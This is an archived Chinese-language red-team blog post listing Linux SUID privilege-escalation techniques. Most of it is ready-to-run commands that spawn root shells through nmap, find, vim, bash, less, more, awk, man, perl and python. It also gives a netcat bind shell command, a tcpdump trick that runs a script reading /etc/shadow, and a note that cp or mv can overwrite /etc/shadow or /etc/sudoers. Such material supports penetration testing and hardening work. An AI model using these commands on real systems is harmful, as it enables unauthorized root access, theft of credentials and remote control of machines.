---
title: SUID Privilege Escalation
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/SUID_Privilege_Escalation.html
published_at: '2017-12-20'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Privilege Escalation
summary: Linux提权中，可以用的SUID文件来提权，SUID的作用就是：让本来没有相应权限的用户运行这个程序时，可以访问没有权限访问的资源。通常可以使用一下命令来找有SUID标志位的文件：123find / -user root -perm
  -4000 -print 2>/dev/nullfind / -perm -u=s...
license: 版权归原作者所有
content_hash: sha256:43eb60301ce8704cd469da3ca61010769111e54b471be9e08cca7b26ae97c279
---

> **原文标题**：SUID Privilege Escalation
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/SUID_Privilege_Escalation.html>
> **发布日期**：2017-12-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

Linux提权中，可以用的SUID文件来提权，SUID的作用就是：让本来没有相应权限的用户运行这个程序时，可以访问没有权限访问的资源。通常可以使用一下命令来找有SUID标志位的文件：

```bash
find / -user root -perm -4000 -print 2>/dev/null
find / -perm -u=s -type f 2>/dev/null
find / -user root -perm -4000 -exec ls -ldb {} \;
```

例如nmap

```bash
ls -l /usr/bin/nmap
-rwsr-xr-x 1 root root 780676 2008-04-08 10:04 /usr/bin/nmap
```

存在**s** 则表示其存在SUID标志位，并拥有root的执行权限。以下是几类可用于提权的文件总结：

## 1.Nmap

老版本的nmap（2.02-5.21）有 interactive，是允许用户执行系统命令的。提权方式

```bash
nmap --interactive
```

之后执行命令：

```bash
nmap> !sh
sh-3.2# whoami
root
```

msf中的模块为：

```bash
exploit/unix/local/setuid_nmap
```

## 2.Find

```bash
touch test
find test -exec whoami \;
```

如果服务器上装了nc，可以直接使用以下命令进行监听：

```bash
find test -exec netcat -lvp 5555 -e /bin/sh \;
```

之后进行连接：

```bash
netcat 192.168.1.100 5555
```

则可获取root shell

## 3.vim/vi

打开vim,按下ESC

```bash
:set shell=/bin/sh
:shell
```

则可执行命令

## 4.bash

```bash
bash -p
bash-3.2# id
uid=1002(service) gid=1002(service) euid=0(root) groups=1002(service)
```

## 5.less

```bash
less /etc/passwd
!/bin/sh
```

## 6.more

```bash
more /home/pelle/myfile
!/bin/bash
```

## 7.cp

使用cp覆盖 /etc/shadow

## 8.mv

使用mv 覆盖 /etc/shadow 或者/etc/sudoers

## 9.awk

```bash
awk 'BEGIN {system("/bin/bash")}'
```

## 10.man

```bash
man passwd
!/bin/bash
```

## 11.python/perl/ruby/lua/etc

perl

```perl
exec "/bin/bash";
```

python

```python
import os
os.system("/bin/bash")
```

## 12.tcpdump

```bash
echo $'id\ncat /etc/shadow' > /tmp/.test
chmod +x /tmp/.test
sudo tcpdump -ln -i eth0 -w /dev/null -W 1 -G 1 -z /tmp/.test -Z root
```

欢迎补充。
